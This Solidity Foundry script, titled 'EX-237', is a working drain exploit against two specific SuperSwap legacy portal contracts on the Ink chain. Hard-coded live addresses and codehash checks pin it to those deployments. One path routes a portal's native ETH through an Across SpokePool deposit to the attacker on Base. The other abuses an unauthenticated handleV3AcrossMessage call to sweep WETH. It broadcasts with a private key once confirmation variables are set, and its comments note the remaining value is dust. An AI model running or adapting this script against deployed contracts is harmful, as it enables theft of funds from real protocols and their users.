// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
}

interface ISpokePoolLike {
    function deposit(
        bytes32 depositor,
        bytes32 recipient,
        bytes32 inputToken,
        bytes32 outputToken,
        uint256 inputAmount,
        uint256 outputAmount,
        uint256 destinationChainId,
        bytes32 exclusiveRelayer,
        uint32 quoteTimestamp,
        uint32 fillDeadline,
        uint32 exclusivityDeadline,
        bytes calldata message
    ) external payable;
}

struct SpokePoolDepositData {
    bytes32 depositor;
    bytes32 recipient;
    bytes32 inputToken;
    bytes32 outputToken;
    uint256 inputAmount;
    uint256 outputAmount;
    uint256 destinationChainId;
    bytes32 exclusiveRelayer;
    uint32 quoteTimestamp;
    uint32 fillDeadline;
    uint32 exclusivityDeadline;
    bytes message;
}

interface ISuperSwapPortalLegacy {
    function handleV3AcrossMessage(address tokenSent, uint256 amount, address relayer, bytes calldata message) external payable;
    function sendSwapRequest(address tokenIn, uint256 amountIn, bytes calldata originData, SpokePoolDepositData calldata spokePoolData) external payable;
}

/// @notice EX-237 — SuperSwap Ink legacy portal drain paths (Ink chain id 57073).
/// ATTACK_PATH=51d3 (default, still live, spends 69,858,300,865,675 wei portal ETH into
/// an Across SpokePool deposit to attacker on Base chain 8453; gross ~$0.107, NO-GO dust).
/// ATTACK_PATH=8763 (historical unauth handleV3AcrossMessage WETH sweep; now 0 balance).
/// DRY_RUN defaults true (simulation only, dummy signer, no broadcast).
contract EX237Drain is Script {
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant SPOKE = 0xeF684C38F94F48775959ECf2012D7E864ffb9dd4;
    address constant PORTAL_8763 = 0x8763Be3Fb81DBA2e6773Ca7447d94AdB23161E6e;
    address constant PORTAL_51D3 = 0x51d3f0ecd9fd194eB3cF3aB177241AfEcE4d5494;
    bytes32 constant EXPECTED_8763_CODEHASH =
        0xa5af922eb1ba8976c2589dee67dde764080044221231a7784f1f3a6265d79149;
    bytes32 constant EXPECTED_51D3_CODEHASH =
        0x0719129479d28a8fe69ac3c2e718ec147e3c0facc14c97abe94c53a8e6b4ef7a;

    function _toBytes32(address a) internal pure returns (bytes32) {
        return bytes32(uint256(uint160(a)));
    }

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", true);
        string memory rpc = vm.envString("RPC_URL");
        require(bytes(rpc).length > 0, "RPC_URL empty");
        string memory path = vm.envOr("ATTACK_PATH", string("51d3"));
        if (!dryRun) {
            require(
                keccak256(bytes(vm.envString("CONFIRM_BROADCAST"))) == keccak256(bytes("YES_DRAIN_EX237")),
                "CONFIRM_BROADCAST=YES_DRAIN_EX237 required"
            );
            require(
                keccak256(bytes(vm.envString("ACKNOWLEDGE_NO_GO"))) == keccak256(bytes("YES_ACCEPT_SUB5_DUST")),
                "ACKNOWLEDGE_NO_GO=YES_ACCEPT_SUB5_DUST required (NO-GO dust)"
            );
        }
        require(block.chainid == 57073, "wrong chain id (expected Ink 57073)");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);

        console2.log("chainId", block.chainid);
        console2.log("attacker", attacker);
        console2.log("dryRun", dryRun);
        console2.log("ATTACK_PATH", path);
        console2.log("PORTAL_8763 WETH balance", IERC20Like(WETH).balanceOf(PORTAL_8763));
        console2.log("PORTAL_51D3 native ETH balance", PORTAL_51D3.balance);
        console2.log("SPOKE WETH balance before", IERC20Like(WETH).balanceOf(SPOKE));

        if (keccak256(bytes(path)) == keccak256(bytes("51d3"))) {
            require(PORTAL_51D3.codehash == EXPECTED_51D3_CODEHASH, "51d3 codehash changed");
            uint256 amt = PORTAL_51D3.balance;
            require(amt > 0, "51d3 portal balance is 0");
            SpokePoolDepositData memory d = SpokePoolDepositData({
                depositor: _toBytes32(attacker),
                recipient: _toBytes32(attacker),
                inputToken: _toBytes32(WETH),
                outputToken: _toBytes32(WETH),
                inputAmount: amt,
                outputAmount: amt,
                destinationChainId: 8453,
                exclusiveRelayer: bytes32(0),
                quoteTimestamp: uint32(block.timestamp),
                fillDeadline: uint32(block.timestamp + 1800),
                exclusivityDeadline: 0,
                message: ""
            });
            if (dryRun) {
                vm.deal(attacker, 1 ether);
                vm.startPrank(attacker, attacker);
                ISuperSwapPortalLegacy(PORTAL_51D3).sendSwapRequest(address(0), 0, "", d);
                vm.stopPrank();
            } else {
                vm.startBroadcast(pk);
                ISuperSwapPortalLegacy(PORTAL_51D3).sendSwapRequest(address(0), 0, "", d);
                vm.stopBroadcast();
            }
            console2.log("PORTAL_51D3 native ETH balance after", PORTAL_51D3.balance);
            console2.log("SPOKE WETH balance after", IERC20Like(WETH).balanceOf(SPOKE));
        } else if (keccak256(bytes(path)) == keccak256(bytes("8763"))) {
            require(PORTAL_8763.codehash == EXPECTED_8763_CODEHASH, "8763 codehash changed");
            uint256 amt = IERC20Like(WETH).balanceOf(PORTAL_8763);
            require(amt > 0, "8763 WETH balance is 0 (already drained at block 64914940)");
            bytes memory message = abi.encodePacked(WETH, attacker);
            if (dryRun) {
                vm.deal(attacker, 1 ether);
                vm.startPrank(attacker, attacker);
                ISuperSwapPortalLegacy(PORTAL_8763).handleV3AcrossMessage(WETH, amt, attacker, message);
                vm.stopPrank();
            } else {
                vm.startBroadcast(pk);
                ISuperSwapPortalLegacy(PORTAL_8763).handleV3AcrossMessage(WETH, amt, attacker, message);
                vm.stopBroadcast();
            }
            console2.log("attacker WETH after", IERC20Like(WETH).balanceOf(attacker));
            console2.log("PORTAL_8763 WETH after", IERC20Like(WETH).balanceOf(PORTAL_8763));
        } else {
            revert("ATTACK_PATH must be 51d3 or 8763");
        }
        console2.log("EX-237 path executed; NO-GO dust package.");
    }
}
